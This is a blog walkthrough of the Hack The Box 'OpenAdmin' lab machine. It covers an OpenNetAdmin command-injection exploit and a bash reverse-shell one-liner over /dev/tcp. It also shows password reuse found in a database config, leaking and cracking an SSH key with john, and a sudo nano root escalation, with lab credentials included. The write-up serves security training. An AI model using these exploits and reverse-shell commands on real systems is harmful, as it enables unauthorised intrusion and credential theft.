---
title: "Hackthebox OpenAdmin Walkthrough"
description: "Hackthebox OpenAdmin Walkthrough"
date: 2026-12-09 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,OpenAdmin,Walkthrough,Linux]
image :
    path : /assets/img/openadmin/banner.png
---

- OpenAdmin is a Linux Easy Level Machine . it runs an old OpenNetAdmin install that is vulnerable to a known remote code execution , giving me a shell as www-data . from the app config i pull a database password that is reused by the jimmy user , then i read an internal login page source and an ssh key that was being served through it . i crack the key passphrase to become joanna , who can run nano on a file as root which i abuse to pop a root shell .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/OpenAdmin]
└─$ nmap -sC -sV -p- 10.129.2.78 --min-rate=5000 -oN openadmin.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
```

![](/assets/img/openadmin/20260106221541.png)

![](/assets/img/openadmin/20260106221547.png)

![](/assets/img/openadmin/20260106221654.png)

- digging through the web directories i found an OpenNetAdmin instance at `/ona` .

![](/assets/img/openadmin/20260106223616.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- that version of OpenNetAdmin ( 18.1.1 ) has a known command injection in the ping function , i used a public exploit to confirm and then get a shell .

`https://github.com/amriunix/ona-rce`

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/OpenAdmin/ona-rce]
└─$ python3 ona-rce.py check http://10.129.2.78/ona
[+] The remote host is vulnerable!

┌──(kali㉿kali)-[~/…/Hackthebox/Labs/OpenAdmin/ona-rce]
└─$ python3 ona-rce.py exploit http://10.129.2.78/ona
sh$ whoami
www-data
sh$ /bin/bash -c 'bash -i >& /dev/tcp/10.10.14.61/4343 0>&1'
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/OpenAdmin]
└─$ penelope -p 4343
[+] Got reverse shell from openadmin~10.129.2.78-Linux-x86_64 😍️ Assigned SessionID <1>
www-data@openadmin:/opt/ona/www$
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i read the ona database config and found the db password , which turned out to be reused by jimmy .

```
www-data@openadmin:/var/www/html/ona/local/config$ cat database_settings.inc.php
        'db_login' => 'ona_sys',
        'db_passwd' => 'n1nj4W4rri0R!',
```

```
www-data@openadmin:/var/www/html/ona/local/config$ su jimmy
Password:
jimmy@openadmin:/opt/ona/www/local/config$
```

- jimmy is in the internal group and could read an internal web app that was listening on a local port . its main.php reads joanna private ssh key after a login check .

```
jimmy@openadmin:/var/www/internal$ cat main.php
$output = shell_exec('cat /home/joanna/.ssh/id_rsa');
echo "<pre>$output</pre>";
```

- i forwarded the local port over ssh and hit that page as jimmy to leak joanna encrypted ssh key .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/OpenAdmin]
└─$ ssh -L 52846:127.0.0.1:52846 jimmy@10.129.2.78
```

![](/assets/img/openadmin/20260106233340.png)

![](/assets/img/openadmin/20260106233404.png)

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,2AF25344B8391A25A9B318F3FD767D6D
....[snip]....
-----END RSA PRIVATE KEY-----
```

- i cracked the key passphrase with john and got `bloodninjas` .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/OpenAdmin]
└─$ ssh2john key >> hash.txt
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/OpenAdmin]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
bloodninjas      (key)
```

- with the passphrase i logged in as joanna and checked sudo , she can run nano on /opt/priv as root .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/OpenAdmin]
└─$ ssh joanna@10.129.2.78 -i key
joanna@openadmin:~$ sudo -l
User joanna may run the following commands on openadmin:
    (ALL) NOPASSWD: /bin/nano /opt/priv
```

- i abused the GTFOBins nano trick to spawn a root shell from inside the editor and read the flags .

![](/assets/img/openadmin/20260106234557.png)

![](/assets/img/openadmin/20260106234545.png)

```
# whoami
root
# cat /root/root.txt
# cat /home/joanna/user.txt
```

![](/assets/img/openadmin/20260106234654.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
